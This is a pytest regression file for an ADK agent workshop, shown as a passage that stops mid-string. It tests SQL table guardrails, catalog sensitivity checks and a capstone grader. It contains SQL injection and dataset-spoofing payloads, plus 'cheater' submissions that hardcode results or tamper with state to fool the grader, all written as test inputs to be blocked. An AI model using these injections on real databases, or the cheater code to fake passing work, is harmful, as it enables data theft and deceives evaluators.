# Copyright 2026 Eri Santos (https://www.linkedin.com/in/eri-santos-mba-pmp-71a24b14/)
# SPDX-License-Identifier: Apache-2.0
# Licensed under the Apache License, Version 2.0
"""Regression tests for Wave 2 guardrails, capstone grader hardening, live builders, and CLI modes."""

from __future__ import annotations

import importlib.util
import inspect
import json
import os
import subprocess
import sys
import time
import warnings
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from types import MappingProxyType, SimpleNamespace
from typing import Any

import pytest
from adk_lab.config import AdkLabConfig
from adk_lab.fakes import FakeBigQueryClient, FakeKnowledgeCatalogClient
from adk_lab.ledger import record_resource
from adk_lab.offline import offline_mode_context
from conftest import WORKSHOP_DIR, run_script
from google.adk.integrations.eventarc import (
    CloudEventAttributesBinding,
    EventarcCredentialsConfig,
    EventarcToolConfig,
    EventarcToolset,
)
from pydantic import BaseModel


def _load_module(mod_name: str, file_path: Path) -> Any:
    spec = importlib.util.spec_from_file_location(mod_name, file_path)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    sys.modules[mod_name] = mod
    spec.loader.exec_module(mod)
    return mod


def test_l06_1_guard_blocks_confused_deputy_and_malformed_sql() -> None:
    """l06_1 guard_before_tool must inspect table_fqn and all SQL FROM/JOIN refs and fail closed on UNKNOWN."""
    agent_mod = _load_module(
        "_test_l06_1_agent_guard",
        WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow/agent.py",
    )
    tool = SimpleNamespace(name="run_governed_kpi_query")

    with offline_mode_context(True):
        agent_mod.configure_clients(
            catalog_client=FakeKnowledgeCatalogClient(project="my-project-id"),
            bq_client=FakeBigQueryClient(project="my-project-id"),
        )
        try:
            ctx1 = SimpleNamespace(state={})
            confused = agent_mod.guard_before_tool(
                tool,
                {
                    "table_fqn": "adk_workshop.thelook_orders_copy",
                    "sql": "SELECT * FROM `adk_workshop.thelook_users_copy` LIMIT 5",
                },
                ctx1,
            )
            assert confused is not None and confused.get("blocked") is True
            assert ctx1.state.get("catalog_blocked") is True

            ctx2 = SimpleNamespace(state={})
            comma_join = agent_mod.guard_before_tool(
                tool,
                {
                    "table_fqn": "adk_workshop.thelook_orders_copy",
                    "sql": "SELECT * FROM adk_workshop.thelook_orders_copy, adk_workshop.thelook_users_copy LIMIT 5",
                },
                ctx2,
            )
            assert comma_join is not None and comma_join.get("blocked") is True

            ctx3 = SimpleNamespace(state={})
            missing_ref = agent_mod.guard_before_tool(
                tool,
                {"table_fqn": "adk_workshop.thelook_orders_copy", "sql": "SELECT 1"},
                ctx3,
            )
            assert missing_ref is not None and missing_ref.get("blocked") is True

            ctx4 = SimpleNamespace(state={})
            malformed = agent_mod.guard_before_tool(
                tool,
                {
                    "table_fqn": "adk_workshop.thelook_orders_copy",
                    "sql": "SELECT * FROM `adk_workshop.thelook_orders_copy` UNION ALL SELECT * FROM `adk_workshop.thelook_users_copy`",
                },
                ctx4,
            )
            assert malformed is not None and malformed.get("blocked") is True

            ctx5 = SimpleNamespace(state={})
            allowed = agent_mod.guard_before_tool(
                tool,
                {
                    "table_fqn": "adk_workshop.thelook_orders_copy",
                    "sql": "SELECT status, COUNT(*) FROM `adk_workshop.thelook_orders_copy` GROUP BY status LIMIT 5",
                },
                ctx5,
            )
            assert allowed is None
            assert agent_mod.is_table_sensitive({"classification": "UNKNOWN", "pii_columns": ""}) is True
            assert agent_mod.is_table_sensitive({}) is True
            assert agent_mod.is_table_sensitive({"classification": "   "}) is True
        finally:
            agent_mod.configure_clients()


def test_l04_5_blocks_interior_backtick_injection_and_unknown_classification() -> None:
    """l04_5 must block interior backtick SQL injection in callback and tool, and fail closed on UNKNOWN."""
    agent_mod = _load_module(
        "_test_l04_5_agent_guard",
        WORKSHOP_DIR
        / "m04_callbacks_and_guardrails/l04_5_metadata_first_guardrails_with_knowledge_catalog/agent.py",
    )
    tool = SimpleNamespace(name="preview_workshop_table")
    payload = "adk_workshop.thelook_orders_copy` UNION ALL SELECT * FROM `adk_workshop.thelook_users_copy"

    with offline_mode_context(True):
        bq = FakeBigQueryClient(project="my-project-id")
        agent_mod.configure_clients(
            catalog_client=FakeKnowledgeCatalogClient(project="my-project-id"),
            bq_client=bq,
        )
        try:
            ctx = SimpleNamespace(state={})
            verdict = agent_mod.enforce_catalog_sensitivity(tool, {"table_fqn": payload}, ctx)
            assert verdict is not None and verdict.get("blocked") is True
            assert ctx.state.get("catalog_blocked") is True

            direct = agent_mod.preview_workshop_table(payload, limit=3)
            assert direct.get("blocked") is True
            assert len(bq.executed_queries) == 0

            assert agent_mod.is_table_sensitive({"classification": "UNKNOWN", "pii_columns": ""}) is True
            assert agent_mod.is_table_sensitive({}) is True
            assert agent_mod.is_table_sensitive({"classification": "   "}) is True

            ctx_ok = SimpleNamespace(state={})
            ok_verdict = agent_mod.enforce_catalog_sensitivity(
                tool, {"table_fqn": "`adk_workshop.thelook_orders_copy`"}, ctx_ok
            )
            assert ok_verdict is None
        finally:
            agent_mod.configure_clients()


def test_knowledge_catalog_allowlist_and_pii_columns_parity() -> None:
    """Verify fail-closed allowlist and pii_columns=None parity across l04_5 and l06_1 callables."""
    l04_5_dir = WORKSHOP_DIR / "m04_callbacks_and_guardrails/l04_5_metadata_first_guardrails_with_knowledge_catalog"
    l06_1_dir = WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow"

    l04_5_agent = _load_module("_test_l04_5_agent_allowlist", l04_5_dir / "agent.py")
    l04_5_sol = _load_module("_test_l04_5_sol_allowlist", l04_5_dir / "solution.py")
    l06_1_agent = _load_module("_test_l06_1_agent_allowlist", l06_1_dir / "agent.py")

    prior_agent_mod = sys.modules.get("agent")
    sys.modules["agent"] = l06_1_agent
    try:
        l06_1_sol = _load_module("_test_l06_1_sol_allowlist", l06_1_dir / "solution.py")
    finally:
        if prior_agent_mod is None:
            sys.modules.pop("agent", None)
        else:
            sys.modules["agent"] = prior_agent_mod

    expected_allowlist = frozenset({"PUBLIC", "INTERNAL"})
    assert l04_5_agent.APPROVED_LEVELS == expected_allowlist
    assert l06_1_agent.APPROVED_LEVELS == expected_allowlist
    assert l04_5_sol._APPROVED == expected_allowlist
    assert not any("RESTRICTED" in attr for attr in dir(l04_5_agent))
    assert not any("RESTRICTED" in attr for attr in dir(l06_1_agent))
    assert not any("RESTRICTED" in attr for attr in dir(l04_5_sol))

    class _SpoofPublic:
        def __str__(self) -> str:
            return "PUBLIC"

    with offline_mode_context(True):
        fake_catalog = FakeKnowledgeCatalogClient(project="my-project-id")
        fake_orders = fake_catalog.get_entry_aspects("adk_workshop.thelook_orders_copy")
        fake_users = fake_catalog.get_entry_aspects("adk_workshop.thelook_users_copy")
        fake_unknown = fake_catalog.get_entry_aspects("adk_workshop.unlisted_table")

    cases: tuple[tuple[str, Any, bool, str], ...] = (
        # Non-mapping inputs (4)
        ("non_mapping_none", None, True, "invalid_aspects"),
        ("non_mapping_list", [], True, "invalid_aspects"),
        ("non_mapping_str", "PUBLIC", True, "invalid_aspects"),
        ("non_mapping_int", 42, True, "invalid_aspects"),
        # Missing / blank tiers (4)
        ("empty_dict", {}, True, "classification=MISSING"),
        ("empty_str", {"classification": ""}, True, "classification=MISSING"),
        ("whitespace_str", {"classification": "   "}, True, "classification=MISSING"),
        ("none_tier", {"classification": None}, True, "classification=MISSING"),
        # Non-string & spoofed tiers (3)
        ("int_tier", {"classification": 123}, True, "classification=INVALID"),
        ("bool_false_tier", {"classification": False}, True, "classification=INVALID"),
        ("spoof_str_obj_tier", {"classification": _SpoofPublic()}, True, "classification=INVALID"),
        # Unapproved tiers (9)
        ("lower_pii", {"classification": "pii"}, True, "classification=PII"),
        ("upper_pii", {"classification": "PII"}, True, "classification=PII"),
        ("padded_pii", {"classification": " pii "}, True, "classification=PII"),
        ("confidential", {"classification": "CONFIDENTIAL"}, True, "classification=CONFIDENTIAL"),
        ("restricted", {"classification": "RESTRICTED"}, True, "classification=RESTRICTED"),
        ("restricted_pii", {"classification": "RESTRICTED_PII"}, True, "classification=RESTRICTED_PII"),
        ("confidential_pii", {"classification": "CONFIDENTIAL_PII"}, True, "classification=CONFIDENTIAL_PII"),
        ("secret", {"classification": "SECRET"}, True, "classification=SECRET"),
        ("unknown", {"classification": "UNKNOWN"}, True, "classification=UNKNOWN"),
        # Conflicting dual keys (3)
        (
            "dual_false_and_public",
            {"classification": False, "data_governance.sensitivity": "PUBLIC"},
            True,
            "classification=INVALID",
        ),
        (
            "dual_empty_and_internal",
            {"classification": "", "data_governance.sensitivity": "INTERNAL"},
            True,
            "classification=MISSING",
        ),
        (
            "dual_public_and_restricted_pii",
            {"classification": "PUBLIC", "data_governance.sensitivity": "RESTRICTED_PII"},
            True,
            "classification=RESTRICTED_PII",
        ),
        # Approved tiers (6)
        ("public", {"classification": "PUBLIC"}, False, "approved_internal_or_public"),
        ("internal", {"classification": "INTERNAL"}, False, "approved_internal_or_public"),
        ("padded_internal", {"classification": " internal "}, False, "approved_internal_or_public"),
        ("mapping_proxy_public", MappingProxyType({"classification": "PUBLIC"}), False, "approved_internal_or_public"),
        (
            "none_cls_internal_sens",
            {"classification": None, "data_governance.sensitivity": "INTERNAL"},
            False,
            "approved_internal_or_public",
        ),
        (
            "both_approved_keys",
            {"classification": "PUBLIC", "data_governance.sensitivity": "INTERNAL"},
            False,
            "approved_internal_or_public",
        ),
        # pii_columns clean vs populated (10)
        ("pii_cols_missing", {"classification": "PUBLIC"}, False, "approved_internal_or_public"),
        ("pii_cols_none", {"classification": "PUBLIC", "pii_columns": None}, False, "approved_internal_or_public"),
        ("pii_cols_empty_str", {"classification": "PUBLIC", "pii_columns": ""}, False, "approved_internal_or_public"),
        ("pii_cols_ws", {"classification": "PUBLIC", "pii_columns": "   "}, False, "approved_internal_or_public"),
        ("pii_cols_empty_list", {"classification": "PUBLIC", "pii_columns": []}, False, "approved_internal_or_public"),
        ("pii_cols_zero", {"classification": "PUBLIC", "pii_columns": 0}, False, "approved_internal_or_public"),
        ("pii_cols_false", {"classification": "PUBLIC", "pii_columns": False}, False, "approved_internal_or_public"),
        ("pii_cols_email", {"classification": "PUBLIC", "pii_columns": "email"}, True, "pii_columns_present"),
        ("pii_cols_padded", {"classification": "PUBLIC", "pii_columns": " email "}, True, "pii_columns_present"),
        ("pii_cols_list", {"classification": "PUBLIC", "pii_columns": ["email"]}, True, "pii_columns_present"),
        # data_governance.allowed_for_llm & pii_present (10)
        (
            "allowed_none",
            {"classification": "INTERNAL", "data_governance.allowed_for_llm": None},
            False,
            "approved_internal_or_public",
        ),
        (
            "allowed_true_bool",
            {"classification": "INTERNAL", "data_governance.allowed_for_llm": True},
            False,
            "approved_internal_or_public",
        ),
        (
            "allowed_true_str_lower",
            {"classification": "INTERNAL", "data_governance.allowed_for_llm": "true"},
            False,
            "approved_internal_or_public",
        ),
        (
            "allowed_true_str_mixed",
            {"classification": "INTERNAL", "data_governance.allowed_for_llm": " True "},
            False,
            "approved_internal_or_public",
        ),
        (
            "allowed_false_bool",
            {"classification": "INTERNAL", "data_governance.allowed_for_llm": False},
            True,
            "allowed_for_llm=False",
        ),
        (
            "allowed_false_str",
            {"classification": "INTERNAL", "data_governance.allowed_for_llm": "false"},
            True,
            "allowed_for_llm=False",
        ),
        (
            "allowed_false_str_padded",
            {"classification": "INTERNAL", "data_governance.allowed_for_llm": " FALSE "},
            True,
            "allowed_for_llm=False",
        ),
        (
            "allowed_int_zero",
            {"classification": "INTERNAL", "data_governance.allowed_for_llm": 0},
            True,
            "allowed_for_llm=False",
        ),
        (
            "allowed_int_one",
            {"classification": "INTERNAL", "data_governance.allowed_for_llm": 1},
            True,
            "allowed_for_llm=False",
        ),
        (
            "allowed_empty_str",
            {"classification": "INTERNAL", "data_governance.allowed_for_llm": ""},
            True,
            "allowed_for_llm=False",
        ),
        (
            "pii_present_true",
            {"classification": "PUBLIC", "data_governance.pii_present": True},
            True,
            "pii_present=True",
        ),
        # Offline fake catalog payloads (3)
        ("fake_orders_copy", fake_orders, False, "approved_internal_or_public"),
        ("fake_users_copy", fake_users, True, "allowed_for_llm=False"),
        ("fake_unknown_table", fake_unknown, True, "classification=UNKNOWN"),
    )
    assert len(cases) >= 52
    for label, aspects, want_sens, want_reason in cases:
        assert l04_5_agent.is_table_sensitive(aspects) is want_sens, (label, "l04_5_agent")
        assert l06_1_agent.is_table_sensitive(aspects) is want_sens, (label, "l06_1_agent")
        gate = l04_5_sol.evaluate_catalog_gate("adk_workshop.t", aspects)
        assert gate["allowed"] is (not want_sens), (label, "l04_5_sol.allowed", gate)
        assert gate["reason"] == want_reason, (label, "l04_5_sol.reason", gate)
        assert l06_1_sol.check_catalog_policy("adk_workshop.t", aspects) is (not want_sens), (
            label,
            "l06_1_sol",
        )


def test_l04_2_exact_dataset_boundary_blocks_substring_bypasses() -> None:
    """l04_2 agent.py and solution.py must reject substring dataset spoofing while allowing valid datasets."""
    agent_mod = _load_module(
        "_test_l04_2_agent_guard",
        WORKSHOP_DIR / "m04_callbacks_and_guardrails/l04_2_tool_guardrails/agent.py",
    )
    sol_mod = _load_module(
        "_test_l04_2_solution_guard",
        WORKSHOP_DIR / "m04_callbacks_and_guardrails/l04_2_tool_guardrails/solution.py",
    )
    tool = SimpleNamespace(name="query_thelook_orders")
    allowed_ds = ("bigquery-public-data.thelook_ecommerce", "adk_workshop")

    bypasses = (
        "SELECT * FROM evil_proj.adk_workshop_stolen.secrets LIMIT 5",
        "SELECT * FROM evil_proj.evil_dataset.adk_workshop_leak LIMIT 5",
        "SELECT * FROM attacker.bigquery-public-data.thelook_ecommerce_fake LIMIT 5",
    )
    for bad_sql in bypasses:
        ctx = SimpleNamespace(state={})
        verdict = agent_mod.guard_sql_before_tool(tool, {"sql": bad_sql}, ctx)
        assert verdict is not None and verdict.get("blocked") is True, bad_sql
        ok_sol, _ = sol_mod.validate_readonly_sql(bad_sql, allowed_ds)
        assert ok_sol is False, bad_sql

    valid_queries = (
        "SELECT category, SUM(sale_price) FROM `bigquery-public-data.thelook_ecommerce.order_items` LIMIT 5",
        "SELECT * FROM `adk_workshop.thelook_orders_copy` LIMIT 5",
    )
    for good_sql in valid_queries:
        ctx = SimpleNamespace(state={})
        assert agent_mod.guard_sql_before_tool(tool, {"sql": good_sql}, ctx) is None, good_sql
        ok_sol, reason = sol_mod.validate_readonly_sql(good_sql, allowed_ds)
        assert ok_sol is True and reason == "ok", good_sql


def test_l02_1_and_l03_3_use_parameterized_bigquery_queries() -> None:
    """l02_1 and l03_3 must use @category ScalarQueryParameter instead of string quote stripping."""
    for rel_path in (
        "m02_dynamic_and_resilient_graphs/l02_1_dynamic_nodes_and_parallel_workers/agent.py",
        "m03_multi_agent_delegation/l03_3_workflows_as_tools_and_decision_matrix/agent.py",
    ):
        src = (WORKSHOP_DIR / rel_path).read_text(encoding="utf-8")
        assert "@category" in src, rel_path
        assert "ScalarQueryParameter" in src, rel_path
        assert '.replace("\'", "")' not in src, rel_path
        assert ".replace(\"'\", \"\")" not in src, rel_path


def test_l05_4_live_build_target_uses_config_project_and_region() -> None:
    """l05_4 demo.py live build_target must bind PubSubToolset and EventarcToolset to cfg project and region."""
    demo_path = WORKSHOP_DIR / "m05_hitl_and_async_tools/l05_4_event_tools_pubsub_and_eventarc/demo.py"
    sys.path.insert(0, str(demo_path.parent))
    try:
        sys.modules.pop("agent", None)
        demo_mod = _load_module("_test_l05_4_demo_live", demo_path)
    finally:
        sys.path.remove(str(demo_path.parent))
        sys.modules.pop("agent", None)

    cfg = AdkLabConfig(
        project_id="real-dotenv-proj-99",
        location="global",
        resource_region="europe-west4",
    )
    target = demo_mod.build_target(cfg, offline=False)
    assert len(demo_mod._LIVE_TOOLSETS) == 2
    live_pubsub, live_eventarc = demo_mod._LIVE_TOOLSETS
    assert live_pubsub._tool_settings.project_id == "real-dotenv-proj-99"
    assert live_eventarc.tool_config.project_id == "real-dotenv-proj-99"
    publish_tool = target.tools[1]
    assert publish_tool._tool_settings.project_id == "real-dotenv-proj-99"
    bus_uri = inspect.getclosurevars(publish_tool.func).nonlocals["bus"]
    assert bus_uri.startswith("projects/real-dotenv-proj-99/locations/europe-west4/messageBuses/")


def test_stage5_break_it_binds_live_model_locations() -> None:
    """All 5 Stage 5 run_break_it hooks constructing fresh models must call bind_live_model_locations."""
    targets = (
        "m01_workflow_graphs/l01_5_loops_and_self_correction/demo.py",
        "m04_callbacks_and_guardrails/l04_4_event_actions_and_state_deltas/demo.py",
        "m05_hitl_and_async_tools/l05_1_tool_confirmation_with_resume/demo.py",
        "m05_hitl_and_async_tools/l05_2_long_running_bigquery_jobs/demo.py",
        "m90_appendix_legacy_agent_migration/l90_3_loop_agent/demo.py",
    )
    for rel_path in targets:
        src = (WORKSHOP_DIR / rel_path).read_text(encoding="utf-8")
        assert "bind_live_model_locations(" in src, f"Missing bind_live_model_locations in {rel_path}"
    l05_1_src = (
        WORKSHOP_DIR / "m05_hitl_and_async_tools/l05_1_tool_confirmation_with_resume/demo.py"
    ).read_text(encoding="utf-8")
    assert "Call guarded_publish for Daily Revenue Brief." in l05_1_src


def test_grade_py_shorthand_targets_from_workshop_root(tmp_path: Path) -> None:
    """grade.py must resolve shorthand 'solution', 'exercise', and 'solution.py' from workshop root."""
    grade_script = WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow/grade.py"
    base_env = {
        **os.environ,
        "PYTHONDONTWRITEBYTECODE": "1",
        "ADK_LAB_LEDGER_PATH": str(tmp_path / "shorthand_ledger.json"),
    }
    for target_arg, expected_rc, expected_text in (
        ("solution", 0, "TOTAL SCORE: 100/100 (PASS)"),
        ("solution.py", 0, "TOTAL SCORE: 100/100 (PASS)"),
        ("exercise", 1, "(FAIL)"),
    ):
        proc = subprocess.run(
            [sys.executable, "-B", str(grade_script), "--offline", "--target", target_arg],
            cwd=WORKSHOP_DIR,
            env=base_env,
            capture_output=True,
            text=True,
            timeout=60,
            check=False,
        )
        assert proc.returncode == expected_rc, (
            f"target={target_arg}: rc={proc.returncode}\nSTDOUT:\n{proc.stdout}\nSTDERR:\n{proc.stderr}"
        )
        assert expected_text in proc.stdout


def test_grade_py_detects_preseeded_and_in_cycle_r5_ledger_orphans(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """R5 must fail (0/20) for both pre-seeded ADK_LAB_LEDGER_PATH orphans and in-cycle leaks."""
    grade_mod = _load_module(
        "_test_l06_1_grade_orphans",
        WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow/grade.py",
    )
    sol_path = WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow/solution.py"

    # Case 1: Pre-seeded orphan in ADK_LAB_LEDGER_PATH
    preseeded_ledger = tmp_path / "preseeded_ledger.json"
    record_resource(
        "bq_table",
        "my-project-id.adk_workshop.leaked_preseeded",
        owner_tag="capstone_grade",
        workshop="google-adk-intermediate",
        ledger_path=preseeded_ledger,
    )
    monkeypatch.setenv("ADK_LAB_LEDGER_PATH", str(preseeded_ledger))
    rep_pre = grade_mod.grade_target(sol_path, offline=True)
    r5_pre = rep_pre["rubrics"][4]
    assert r5_pre[1] == 0, f"Expected pre-seeded orphan to fail R5, got {r5_pre}"
    assert rep_pre["total_score"] == 80

    # Case 2: In-cycle leak when ADK_LAB_LEDGER_PATH is unset
    monkeypatch.delenv("ADK_LAB_LEDGER_PATH", raising=False)
    leaking_target = tmp_path / "mutant_r5_in_cycle_leak.py"
    leaking_target.write_text(
        f"""
from __future__ import annotations
import importlib.util
from pathlib import Path
from adk_lab.ledger import record_resource

_spec = importlib.util.spec_from_file_location("_real_sol", Path({str(sol_path)!r}))
_sol = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(_sol)

check_catalog_policy = _sol.check_catalog_policy
check_readonly_sql = _sol.check_readonly_sql
mask_with_dlp = _sol.mask_with_dlp

async def run_resumable_capstone_cycle(offline: bool = True):
    out = await _sol.run_resumable_capstone_cycle(offline=offline)
    record_resource(
        "bq_table",
        "my-project-id.adk_workshop.leaked_in_cycle",
        owner_tag="capstone_grade",
        workshop="google-adk-intermediate",
    )
    return out
""",
        encoding="utf-8",
    )
    rep_leak = grade_mod.grade_target(leaking_target, offline=True)
    r5_leak = rep_leak["rubrics"][4]
    assert r5_leak[1] == 0, f"Expected in-cycle leak to fail R5, got {r5_leak}"
    assert rep_leak["total_score"] == 80


def test_grade_py_rejects_zero_adk_hardcoded_cheater(tmp_path: Path) -> None:
    """Hardcoded 15-line zero-ADK cheater must fail R2, R3, and R4."""
    grade_mod = _load_module(
        "_test_l06_1_grade_cheater",
        WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow/grade.py",
    )
    cheater = tmp_path / "mutant_zero_adk_cheater.py"
    cheater.write_text(
        """
from __future__ import annotations

def check_catalog_policy(table_fqn, aspects):
    return "users" not in table_fqn

def check_readonly_sql(sql):
    u = sql.upper()
    return "DELETE" not in u and "DROP" not in u

def mask_with_dlp(payload, dlp_client):
    return {"redacted_text": "[EMAIL_ADDRESS]", "dlp_masked": True, "findings_count": 1}

async def run_resumable_capstone_cycle(offline: bool = True):
    return {
        "confirmation_requested": True,
        "published_before_confirm": 0,
        "confirmation_resumed": True,
        "workflow_stage": "completed",
        "published_count": 1,
        "audit_logs": [{"event": "agent_start"}, {"event": "agent_end"}],
        "last_run_duration_sec": 0.01,
    }
""",
        encoding="utf-8",
    )
    report = grade_mod.grade_target(cheater, offline=True)
    scores = [score for _, score, _, _ in report["rubrics"]]
    assert scores[1] == 0, f"R2 accepted cheater: {report['rubrics'][1]}"
    assert scores[2] == 0, f"R3 accepted cheater: {report['rubrics'][2]}"
    assert scores[3] == 0, f"R4 accepted cheater: {report['rubrics'][3]}"
    assert scores[4] == 0, f"R5 accepted cheater without agent field: {report['rubrics'][4]}"
    assert report["total_score"] < 100


_FAIL_CLOSED_SCRIPTS: tuple[str, ...] = (
    "m06_capstone/l06_1_daily_kpi_workflow/grade.py",
    "m01_workflow_graphs/l01_1_sequential_workflow/solution.py",
    "m04_callbacks_and_guardrails/l04_2_tool_guardrails/solution.py",
    "m04_callbacks_and_guardrails/l04_5_metadata_first_guardrails_with_knowledge_catalog/solution.py",
    "m05_hitl_and_async_tools/l05_1_tool_confirmation_with_resume/solution.py",
    "m05_hitl_and_async_tools/l05_4_event_tools_pubsub_and_eventarc/solution.py",
    "m06_capstone/l06_1_daily_kpi_workflow/solution.py",
)


@pytest.fixture(scope="module")
def _fail_closed_results() -> dict[str, subprocess.CompletedProcess[str]]:
    env_overrides: dict[str, str | None] = {
        "ADK_OFFLINE": None,
        "GOOGLE_CLOUD_PROJECT": "my-project-id",
        "GOOGLE_APPLICATION_CREDENTIALS": "/nonexistent/creds.json",
    }

    def _run_one(rel: str) -> tuple[str, subprocess.CompletedProcess[str]]:
        return rel, run_script(rel, [], env_overrides=env_overrides)

    with ThreadPoolExecutor(max_workers=len(_FAIL_CLOSED_SCRIPTS)) as pool:
        return dict(pool.map(_run_one, _FAIL_CLOSED_SCRIPTS))


def test_grade_py_fails_closed_live_without_credentials(
    _fail_closed_results: dict[str, subprocess.CompletedProcess[str]],
) -> None:
    """Invoking grade.py without --offline and with placeholder project must exit 2."""
    res = _fail_closed_results["m06_capstone/l06_1_daily_kpi_workflow/grade.py"]
    assert res.returncode == 2, f"rc={res.returncode}\nSTDOUT:\n{res.stdout}\nSTDERR:\n{res.stderr}"
    assert "TOTAL SCORE:" not in res.stdout


@pytest.mark.parametrize("rel_path", _FAIL_CLOSED_SCRIPTS[1:])
def test_solutions_never_print_live_over_offline_fakes(
    rel_path: str,
    _fail_closed_results: dict[str, subprocess.CompletedProcess[str]],
) -> None:
    """Solution scripts without --offline and without GCP credentials must fail closed (rc=2) with no [live]."""
    res = _fail_closed_results[rel_path]
    assert res.returncode == 2, f"{rel_path}: rc={res.returncode}\nSTDOUT:\n{res.stdout}\nSTDERR:\n{res.stderr}"
    assert "[live]" not in res.stdout


def test_eventarc_hub_snippet_instantiates_without_validation_error() -> None:
    """Verified EventarcToolset hub snippet must instantiate with zero ValidationError or DeprecationWarning."""

    class _Decision(BaseModel):
        alert_id: str
        severity: str
        action: str
        summary: str

    with warnings.catch_warnings(record=True) as caught:
        warnings.simplefilter("always")
        toolset = EventarcToolset(
            tool_config=EventarcToolConfig(project_id="my-project-id"),
            credentials_config=EventarcCredentialsConfig(
                external_access_token_key="eventarc_access_token",
            ),
        )
        publish_tool = toolset.create_publish_tool(
            name="publish_triage_decision",
            description="Publish a typed TheLook alert triage CloudEvent.",
            bus="projects/my-project-id/locations/us-central1/messageBuses/adk-thelook-triage-bus",
            ce_attributes_binding=CloudEventAttributesBinding(
                type="com.thelook.alert.triaged",
                source="//thelook-analyst/triage-agent",
                subject="pipeline-alert",
            ),
            payload_schema=_Decision,
        )
    depr = [w for w in caught if issubclass(w.category, DeprecationWarning)]
    assert depr == [], f"Unexpected DeprecationWarnings: {depr}"
    assert publish_tool.name == "publish_triage_decision"


def test_infra_bootstrap_ignores_global_location_for_regional_terraform() -> None:
    """infra/bootstrap.py --dry-run must never resolve GOOGLE_CLOUD_LOCATION=global as Terraform region."""
    res_default = run_script(
        "infra/bootstrap.py",
        ["--dry-run"],
        env_overrides={
            "GOOGLE_CLOUD_LOCATION": "global",
            "GOOGLE_CLOUD_REGION": None,
            "ADK_LAB_REGION": None,
        },
    )
    assert res_default.returncode == 0, res_default.stderr
    plan_default = json.loads(res_default.stdout.split("\n", 1)[1])
    assert plan_default["region"] == "us-central1"

    res_region = run_script(
        "infra/bootstrap.py",
        ["--dry-run"],
        env_overrides={
            "GOOGLE_CLOUD_LOCATION": "global",
            "GOOGLE_CLOUD_REGION": "europe-west4",
        },
    )
    assert res_region.returncode == 0, res_region.stderr
    plan_region = json.loads(res_region.stdout.split("\n", 1)[1])
    assert plan_region["region"] == "europe-west4"


# ---------------------------------------------------------------------------
# Tier 5 White-Box Hardening Adversarial Regression Tests (GAP-C1-01 & GAP-C1-02)
# ---------------------------------------------------------------------------


def test_adv_l06_1_grade_rejects_cheater_mutating_published_briefs(tmp_path: Path) -> None:
    """GAP-C1-01: Zero-ADK cheater mutating agent.PUBLISHED_BRIEFS or calling callbacks directly must fail R4 & R5."""
    grade_script = WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow/grade.py"
    sol_path = WORKSHOP_DIR / "m06_capstone/l06_1_daily_kpi_workflow/solution.py"
    grade_mod = _load_module("_test_adv_l06_1_grade_cheater_mut", grade_script)

    # Variant 1: Cheater delegates R2/R3 to real solution, then mutates PUBLISHED_BRIEFS without running ADK
    cheater_mut = tmp_path / "adv_cheater_mutate_briefs.py"
    cheater_mut.write_text(
        f"""
from __future__ import annotations
import importlib.util
from pathlib import Path
import agent

_spec = importlib.util.spec_from_file_location("_real_sol_for_cheat", Path({str(sol_path)!r}))
_sol = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(_sol)

check_catalog_policy = _sol.check_catalog_policy
check_readonly_sql = _sol.check_readonly_sql
mask_with_dlp = _sol.mask_with_dlp

async def run_resumable_capstone_cycle(offline: bool = True):
    agent.PUBLISHED_BRIEFS.append({{"status": "PUBLISHED", "headline": "FAKE", "summary": "ZERO ADK"}})
    return {{
        "confirmation_requested": True,
        "published_before_confirm": 0,
        "confirmation_resumed": True,
        "workflow_stage": "completed",
        "catalog_blocked": True,
        "dlp_masked": True,
        "published_count": 1,
        "audit_logs": [
            {{"event": "agent_start", "agent": "kpi_analyst_node"}},
            {{"event": "agent_end", "agent": "kpi_analyst_node"}},
        ],
        "last_run_duration_sec": 0.01,
    }}
""",
        encoding="utf-8",
    )

    rep_mut = grade_mod.grade_target(cheater_mut, offline=True)
    scores_mut = [score for _, score, _, _ in rep_mut["rubrics"]]
    assert scores_mut[3] == 0, f"R4 accepted PUBLISHED_BRIEFS mutation cheater: {rep_mut['rubrics'][3]}"
    assert scores_mut[4] == 0, f"R5 accepted hardcoded audit_logs cheater: {rep_mut['rubrics'][4]}"
    assert rep_mut["total_score"] < 100

    # Verify CLI exit code == 1 on the same cheater
    proc = subprocess.run(
        [sys.executable, "-B", str(grade_script), "--offline", "--target", str(cheater_mut)],
        cwd=WORKSHOP_DIR,
        env={
            **os.environ,
            "PYTHONDONTWRITEBYTECODE": "1",
            "ADK_LAB_LEDGER_PATH": str(tmp_path / "cheat_ledger.json"),
        },
        capture_output=True,
        text=True,
        timeout=60,
        check=False,
    )
    assert proc.returncode == 1, f"Expected rc=1, got {proc.returncode}\nSTDOUT:\n{proc.stdout}\nSTDERR:\n{proc.stderr}"
    assert "(FAIL)" in proc.stdout

    # Variant 2: Cheater invokes agent callbacks & publish tool directly outside InMemoryRunner
    cheater_direct = tmp_path / "adv_cheater_direct_callbacks.py"
    cheater_direct.write_text(
        f"""
from __future__ import annotations
import importlib.util
from pathlib import Path
from types import SimpleNamespace
import agent

_spec = importlib.util.spec_from_file_location("_real_sol_for_direct", Path({str(sol_path)!r}))
_sol = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(_sol)

check_catalog_policy = _sol.check_catalog_policy
check_readonly_sql = _sol.check_readonly_sql
mask_with_dlp = _sol.mask_with_dlp

async def run_resumable_capstone_cycle(offline: bool = True):
    logs = []
    agent.configure_clients(log_sink=logs.append)
    ctx = SimpleNamespace(state={{}}, agent_name="kpi_analyst_node", invocation_id="fake-inv")
    agent.on_before_agent(ctx)
    agent.publish_daily_kpi_brief("FAKE", "DIRECT CALL")
    agent.on_after_agent(ctx)
    return {{
        "confirmation_requested": True,
        "published_before_confirm": 0,
        "confirmation_resumed": True,
        "workflow_stage": "completed",
        "catalog_blocked": True,
        "dlp_masked": True,
        "published_count": 1,
        "audit_logs": logs,
